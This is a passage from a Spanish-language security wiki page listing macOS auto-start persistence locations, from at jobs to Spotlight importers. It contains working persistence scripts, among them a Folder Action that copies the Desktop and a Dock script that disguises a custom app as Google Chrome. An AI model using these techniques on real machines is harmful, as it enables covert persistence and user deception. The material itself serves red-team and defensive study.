osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` es un detalle de implementación, no una ubicación admitida para instalar una carga útil simplemente escribiendo un archivo. La API antigua `SMLoginItemSetEnabled` ha sido sustituida por `SMAppService` para las nuevas aplicaciones auxiliares; la ruta `/var/db/com.apple.xpc.launchd/loginitems.501.plist` mencionada anteriormente en la página no estaba presente en la máquina de prueba con macOS 26.5.2. Para evaluar los elementos de inicio modernos, utiliza la API de registro y el estado de la interfaz del sistema, no una ruta de base de datos supuesta.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP como elemento de inicio de sesión

(Consulta la sección anterior sobre los elementos de inicio de sesión; esto es una extensión)

Si guardas un archivo **ZIP** como **elemento de inicio de sesión** , la **`Archive Utility`** lo abrirá. Si el archivo ZIP estuviera, por ejemplo, en **`~/Library`** y contuviera la carpeta **`LaunchAgents/file.plist`** con una puerta trasera, se creará esa carpeta (no existe de forma predeterminada) y se añadirá el archivo plist, de modo que la próxima vez que el usuario vuelva a iniciar sesión, se **ejecutará la puerta trasera indicada en el archivo plist**.

Otra opción sería crear los archivos **`.bash_profile`** y **`.zshenv`** en el directorio HOME del usuario; así, esta técnica seguiría funcionando aunque ya existiera la carpeta LaunchAgents.

### At

Análisis: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Pero hay que **ejecutar** **`at`** y debe estar **habilitado**
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Ubicación

- Hay que **ejecutar** **`at`** y debe estar **habilitado**

#### <span class="translation-source-anchor" id="description-4"></span>**Descripción**

Las tareas `at` están diseñadas para **programar tareas únicas** que se ejecuten en momentos determinados. A diferencia de los trabajos cron, las tareas `at` se eliminan automáticamente después de ejecutarse. Es fundamental tener en cuenta que estas tareas persisten tras reiniciar el sistema, por lo que pueden suponer un riesgo de seguridad en determinadas circunstancias.<sup>[[16]](#references)</sup>

El archivo `com.apple.atrun.plist` incluido tiene `Disabled = true`, pero launchd mantiene por separado las anulaciones efectivas de habilitación y deshabilitación. En el equipo de prueba con macOS 26.5.2, `launchctl print-disabled system` indicó que `com.apple.atrun` estaba **habilitado** , a pesar de esa clave incluida. Comprueba el estado efectivo antes de afirmar que se ejecutarán los trabajos `at`:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Un administrador puede habilitar un servicio `atrun` deshabilitado con `launchctl`; el siguiente ejemplo histórico cambia el estado de un servicio del sistema y **no** se ejecutó en el Mac de investigación:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Esto creará un archivo dentro de una hora:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Comprueba la cola de trabajos con `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Arriba podemos ver dos trabajos programados. Podemos mostrar los detalles de un trabajo con `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Si las tareas AT no están habilitadas, las tareas creadas no se ejecutarán.

Los **archivos de trabajo** se encuentran en `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

El nombre del archivo contiene la cola, el número del trabajo y la hora programada para su ejecución. Por ejemplo, echemos un vistazo a `a0001a019bdcd2`.

- `a`: esta es la cola
- `0001a`: número de trabajo en hexadecimal, `0x1a = 26`
- `019bdcd2`: hora en hexadecimal. Representa los minutos transcurridos desde la época. `0x019bdcd2` equivale a `26991826` en decimal. Si lo multiplicamos por 60, obtenemos `1619509560`, que corresponde a `GMT: 2021. April 27., Tuesday 7:46:00`.

Si imprimimos el archivo del trabajo, encontramos que contiene la misma información que obtuvimos con `at -c`.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Alertas de apertura de archivos en Calendario

- **Destino de escritura:** Un paquete de app ejecutable u otro archivo **ya seleccionado** por una alerta personalizada **Abrir archivo** de un evento de Calendario. Crear o editar la alerta requiere acceso al evento del calendario mediante Calendario o una fuente de datos de calendario autorizada; escribir un archivo cualquiera no crea una alerta.
- **Activador:** La hora programada de la alerta en un Mac donde Calendario procesa el evento. Un evento recurrente puede repetir la acción. La [guía actual de Calendario de Apple](https://support.apple.com/guide/calendar/icl1012/mac) confirma la opción de alerta **Personalizada → Abrir archivo** en macOS 26.
- **Identidad de ejecución y controles:** Calendario abre el archivo elegido para el usuario que inició sesión, mediante la aplicación asociada. Al iniciar un paquete de app, es posible que se ejecute su código como ese usuario, sujeto a Gatekeeper, la cuarentena y otras comprobaciones de macOS. Es posible que un archivo de script normal simplemente se abra en un editor; su extensión por sí sola no demuestra que se ejecute código.

Para evaluar un posible candidato de forma segura, inspecciona la alerta del evento en Calendario y los permisos del archivo seleccionado. Esta vía se documentó a partir de la guía de Apple y **no** se probó en el Mac de investigación, ya que hacerlo modificaría un calendario activo y requeriría esperar a un evento del escritorio. En una cuenta desechable, una prueba puede seleccionar un paquete de app que solo contenga un marcador, configurar una alerta Abrir archivo para una hora próxima, confirmar que se inicia y luego eliminar el evento y la app.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Automatizaciones de Atajos en macOS

- **Destino de escritura:** Un archivo ejecutable **ya referenciado** por una acción de un atajo, o un atajo existente que un usuario autorizado pueda editar. Un archivo `.shortcut` cualquiera o escribir en una base de datos de Atajos no documentada no es un método compatible para registrar automatizaciones.
- **Activador e identidad:** Un evento de automatización configurado previamente y habilitado, como una hora del día o un evento de una app, invoca el atajo para el usuario que inició sesión. La [guía actual de automatizaciones para Mac de Apple](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) enumera los eventos compatibles, explica cuándo puede ejecutarse una automatización sin preguntar y describe cómo eliminar un activador. La [guía de privacidad de Atajos de Apple](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) exige **Permitir ejecutar scripts** para las acciones de script, y algunas acciones pueden seguir solicitando permisos.

Esta es una vía condicional de escritura a ejecución **solo cuando la acción existente carga un destino en el que se puede escribir**. Crear una automatización nueva mediante la interfaz cambia la configuración activa y no se intentó en el Mac de investigación. En una cuenta desechable, un propietario puede configurar un atajo programado para una hora del día cuyo script cree `/tmp/ht-shortcuts-marker`, habilitar los permisos necesarios, confirmar que el marcador aparece después del evento y, a continuación, eliminar la automatización, el atajo y el marcador.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Acciones de Automator y Acciones rápidas

- **Destinos de escritura:** `~/Library/Automator/*.action` (usuario) y `/Library/Automator/*.action` (administrador) para paquetes de acciones. Un flujo de trabajo de Acción rápida guardado suele ubicarse en `~/Library/Services/*.workflow`; comprueba la ruta real del flujo de trabajo seleccionada por el usuario. La [referencia al framework Automator de Apple](https://developer.apple.com/documentation/automator) enumera los directorios de búsqueda de acciones.
- **Desencadenante:** Automator carga los paquetes de acciones disponibles cuando se ejecuta, pero la tarea de una acción se ejecuta cuando se ejecuta un flujo de trabajo que la utiliza. Una acción rápida se ejecuta cuando el usuario la selecciona en Finder, Servicios u otro menú disponible. Un flujo de trabajo de Acción de carpeta se ejecuta cuando se añaden elementos a su carpeta **ya adjunta** , y un flujo de trabajo de Alarma de calendario se ejecuta a la hora del evento. [Los tipos de flujo de trabajo de Apple](https://support.apple.com/guide/automator/aut7cac58839/mac) distinguen estos eventos. Escribir una acción o un flujo de trabajo no adjunta una carpeta ni programa un evento del calendario.
- **Identidad de ejecución y requisitos:** La cuenta que ejecuta el flujo de trabajo; Automator o la app que lo invoca debe cargar la acción, y las comprobaciones actuales de firma de código o privacidad deben permitirlo. Un paquete de acciones modificable al que ya hace referencia un flujo de trabajo activo es un caso distinto de instalar una acción nueva y esperar a que se seleccione.

Los directorios del usuario `Automator` y `Services` estaban presentes en el Mac de prueba con macOS 26.5.2; `/Library/Automator` no existía. No se creó, adjuntó ni ejecutó ningún flujo de trabajo activo. Usa una cuenta desechable y una acción o flujo de trabajo que solo cree un marcador para confirmar una ruta de carga específica. La sección independiente [Acciones de carpeta](#folder-actions) trata con más detalle ese origen de eventos.

### <span class="translation-source-anchor" id="folder-actions"></span>Acciones de carpeta

Descripción: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Descripción: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Útil para eludir el entorno aislado: [✅](https://emojipedia.org/check-mark-button)
  - Pero debes poder llamar a `osascript` con argumentos para contactar con **`System Events`** y configurar las Acciones de carpeta
- Elusión de TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Tiene algunos permisos básicos de TCC, como los de Escritorio, Documentos y Descargas

#### <span class="translation-source-anchor" id="location-14"></span>Ubicación

- **`/Library/Scripts/Folder Action Scripts`**
  - Se requiere acceso root
  - **Desencadenante**: Acceso a la carpeta especificada
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Desencadenante**: Acceso a la carpeta especificada

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Descripción y explotación

Las Acciones de carpeta son scripts que se activan automáticamente cuando se producen cambios en una carpeta, como añadir o quitar elementos, o al realizar otras acciones, como abrir o cambiar el tamaño de la ventana de la carpeta. Estas acciones se pueden utilizar para diversas tareas y activarse de distintas maneras, como mediante la interfaz de Finder o comandos de terminal.<sup>[[17]](#references)[[18]](#references)</sup>

Para configurar Acciones de carpeta, tienes opciones como:

1. Crear un flujo de trabajo de Acción de carpeta con [Automator](https://support.apple.com/guide/automator/welcome/mac) e instalarlo como servicio.
2. Adjuntar un script manualmente mediante la opción «Configuración de Acciones de carpeta» del menú contextual de una carpeta.
3. Utilizar OSAScript para enviar mensajes de eventos de Apple a `System Events.app` y configurar una Acción de carpeta de forma programática.
   - Este método es especialmente útil para integrar la acción en el sistema y ofrecer cierto nivel de persistencia.

El siguiente script es un ejemplo de lo que puede ejecutar una Acción de carpeta:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Para que las Acciones de carpeta puedan utilizar el script anterior, compílalo con:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Una vez compilado el script, configura las Acciones de carpeta ejecutando el siguiente script. Este habilitará las Acciones de carpeta globalmente y adjuntará específicamente el script compilado anteriormente a la carpeta Escritorio.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Ejecuta el script de configuración con:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Así se implementa esta persistencia mediante la interfaz gráfica:

Este es el script que se ejecutará:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Compílalo con: `osacompile -l JavaScript -o folder.scpt source.js`

Muévelo a:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Luego, abre la app `Folder Actions Setup`, selecciona la **carpeta que quieras supervisar** y, en tu caso, selecciona **`folder.scpt`** (en mi caso la llamé output2.scp):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Ahora, si abres esa carpeta con **Finder**, se ejecutará el script.

Esta configuración se guardó en el **plist** ubicado en **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** en formato base64.

Ahora, intentemos preparar esta persistencia sin acceso a la interfaz gráfica:

1. **Copia `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** a `/tmp` para hacer una copia de seguridad:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Elimina** las Acciones de carpeta que acabas de configurar:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Ahora que tenemos un entorno limpio

3. Copia el archivo de respaldo: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Abre la app Folder Actions Setup.app para cargar esta configuración: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> Y esto no me funcionó, pero esas son las instrucciones del artículo:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Atajos del Dock

Artículo: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Pero es necesario tener instalada una aplicación maliciosa en el sistema
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Ubicación

- `~/Library/Preferences/com.apple.dock.plist`
  - **Activador**: cuando el usuario hace clic en la app del Dock

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Descripción y explotación

Todas las aplicaciones que aparecen en el Dock se especifican en el plist: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Es posible **añadir una aplicación** simplemente con:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Con algo de **ingeniería social** , podrías **hacerte pasar, por ejemplo, por Google Chrome** en el Dock y ejecutar en realidad tu propio script:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Métodos de entrada

- **Objetivo de escritura:** Un paquete de app de método de entrada que contenga código, instalado en `~/Library/Input Methods/` (usuario) o `/Library/Input Methods/` (administrador). Esto difiere de los archivos de asignación de teclado de texto sin formato `.inputplugin` de Apple, que por sí solos no pueden contener una carga útil de código arbitrario.
- **Activador:** El usuario añade o activa la fuente de entrada en **Ajustes del Sistema → Teclado → Entrada de texto** y luego la selecciona o la usa. El mero hecho de copiar un paquete en el directorio no demuestra que macOS lo vaya a ejecutar. [La guía actual de Apple sobre fuentes de entrada](https://support.apple.com/guide/mac-help/mchl84525d76/mac) describe cómo activar y cambiar de fuente; [La documentación de InputMethodKit de Apple](https://developer.apple.com/documentation/inputmethodkit) abarca los métodos de entrada que contienen código.
- **Identidad de ejecución y controles:** El método se ejecuta con la identidad del usuario que inició sesión, sujeto al registro de métodos de entrada, a la firma de código y a las comprobaciones de seguridad actuales de macOS. Los métodos ya activados que tengan un ejecutable modificable requieren una vía independiente y una revisión de la firma.

La [antigua nota de Apple sobre métodos de entrada de terceros](https://developer.apple.com/library/archive/qa/qa1810/_index.html) ya advertía que copiar ciertos métodos de paleta en estos directorios ni siquiera hace que aparezcan en Fuentes de entrada. En el Mac de investigación con macOS 26.5.2, existe el directorio del usuario, pero no se instaló ni activó ningún paquete, por lo que esta es una vía condicional documentada, no un resultado de ejecución local.

### <span class="translation-source-anchor" id="color-pickers"></span>Selectores de color

Informe: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Útil para eludir el sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Debe realizarse una acción muy específica
  - Terminarás en otro sandbox
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Ubicación

- `/Library/ColorPickers`
  - Se requiere root
  - Activador: usar el selector de color
- `~/Library/ColorPickers`
  - Activador: usar el selector de color

#### <span class="translation-source-anchor" id="description--exploit"></span>Descripción y explotación

**Compila** un paquete de selector de color con tu código (por ejemplo, podrías usar [**este**](https://github.com/viktorstrate/color-picker-plus)) y añade un constructor (como en la sección [Salvapantallas](macos-auto-start-locations.md#screen-saver)) y copia el paquete en `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Luego, cuando se active el selector de color, tu paquete también debería ejecutarse.

Esto depende de que una app compatible abra el panel de color del sistema y seleccione el selector instalado. La [guía de Apple sobre el panel de color](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) describe las ubicaciones heredadas de los paquetes. Una comprobación de la ruta local encontró el servicio XPC heredado del selector de color, pero no había ningún selector instalado ni cargado en el Mac de investigación; no deduzcas que se puede eludir TCC basándote únicamente en la ruta.

Ten en cuenta que el binario que carga tu biblioteca tiene un **entorno aislado muy restrictivo**: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Complementos de sincronización de Finder

**Descripción**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Descripción**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Útil para eludir el entorno aislado: **No, porque debes ejecutar tu propia app**
- Elusión de TCC: depende del entorno aislado y los permisos de la extensión habilitada; no se ha demostrado ninguna elusión general.

#### <span class="translation-source-anchor" id="location-17"></span>Ubicación

- Una app específica

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Descripción y explotación

[**Aquí puedes encontrar**](https://github.com/D00MFist/InSync) un ejemplo de aplicación con una extensión de sincronización de Finder.

Las aplicaciones pueden tener `Finder Sync Extensions`. Esta extensión se incluye dentro de una aplicación que se ejecutará. Además, para que la extensión pueda ejecutar su código, **debe estar firmada** con un certificado válido de desarrollador de Apple, debe estar **aislada** (aunque se podrían añadir excepciones más permisivas) y debe registrarse con algo como:<sup>[[21]](#references)[[22]](#references)</sup>

Una extensión instalada también debe estar **habilitada** y activarse para una ubicación o un elemento pertinente de Finder; no basta con escribir un paquete `.appex` arbitrario. La [API de sincronización de Finder de Apple](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) expone el estado de habilitación. Los comandos `pluginkit` de abajo ilustran el registro y la activación explícitos, no el inicio automático solo por archivo. Esta vía se revisó mediante documentación; no se instaló ni activó ninguna extensión nueva en el Mac de investigación.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Salvapantallas

Guía: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Guía: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Útil para eludir el entorno aislado: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero acabarás en un entorno aislado común de aplicación
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Ubicación

- `/System/Library/Screen Savers`
  - Se requiere root
  - **Activación**: Selecciona el salvapantallas
- `/Library/Screen Savers`
  - Se requiere root
  - **Activación**: Selecciona el salvapantallas
- `~/Library/Screen Savers`
  - **Activación**: Selecciona el salvapantallas

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Descripción y explotación

Crea un proyecto nuevo en Xcode y selecciona la plantilla para generar un **salvapantallas** nuevo. Después, añade tu código, por ejemplo, el siguiente código para generar registros.<sup>[[23]](#references)[[24]](#references)</sup>

**Compílalo** y copia el paquete `.saver` en **`~/Library/Screen Savers`**. Luego, abre la interfaz gráfica del salvapantallas y, con solo hacer clic en él, debería generar muchos registros:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Ten en cuenta que, dado que en los derechos del binario que carga este código (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`) encontrarás **`com.apple.security.app-sandbox`** , estarás **dentro del entorno aislado común de aplicación**.

Código del salvapantallas:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Complementos de Spotlight

guía: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Útil para eludir el entorno aislado: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero acabarás en un entorno aislado de aplicación
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)
  - El entorno aislado parece muy limitado

#### <span class="translation-source-anchor" id="location-19"></span>Ubicación

- `~/Library/Spotlight/`
  - **Desencadenador**: Se crea un archivo nuevo con una extensión gestionada por el complemento de Spotlight.
- `/Library/Spotlight/`
  - **Desencadenador**: Se crea un archivo nuevo con una extensión gestionada por el complemento de Spotlight.
  - Se requieren privilegios de root
- `/System/Library/Spotlight/`
  - **Desencadenador**: Se crea un archivo nuevo con una extensión gestionada por el complemento de Spotlight.
  - Se requieren privilegios de root
- `Some.app/Contents/Library/Spotlight/`
  - **Desencadenador**: Se crea un archivo nuevo con una extensión gestionada por el complemento de Spotlight.
  - Se requiere una aplicación nueva

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Descripción y explotación

Spotlight es la función de búsqueda integrada de macOS, diseñada para proporcionar a los usuarios **acceso rápido y completo a los datos de sus computadoras**.\
Para facilitar esta capacidad de búsqueda rápida, Spotlight mantiene una **base de datos propietaria** y crea un índice **analizando la mayoría de los archivos**, lo que permite realizar búsquedas rápidas tanto en los nombres de archivo como en su contenido.<sup>[[25]](#references)</sup>

El mecanismo subyacente de Spotlight incluye un proceso central llamado «mds», siglas de **«servidor de metadatos».** Este proceso coordina todo el servicio de Spotlight. Además, hay varios daemons «mdworker» que realizan diversas tareas de mantenimiento, como indexar distintos tipos de archivos (`ps -ef | grep mdworker`). Estas tareas son posibles gracias a los complementos de importación de Spotlight, o **«paquetes .mdimporter**», que permiten a Spotlight comprender e indexar contenido en una amplia variedad de formatos de archivo.

Los complementos o paquetes **`.mdimporter`** se encuentran en las ubicaciones mencionadas anteriormente. Es necesario que se descubra un paquete nuevo y que coincida con un tipo de archivo, y Spotlight debe indexar realmente un archivo coincidente; copiar un paquete por sí solo no demuestra que se haya cargado. La [referencia de MDImporter de Apple](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) vincula la carga con un archivo modificado que cumpla los requisitos. Aquí no se probó la ejecución de importadores de Spotlight en macOS 26.

Es posible **encontrar todos los `mdimporters`** cargados en ejecución:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

Y, por ejemplo, **/Library/Spotlight/iBooksAuthor.mdimporter** se utiliza para analizar este tipo de archivos (entre otras, las extensiones `.iba` y `.book`):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
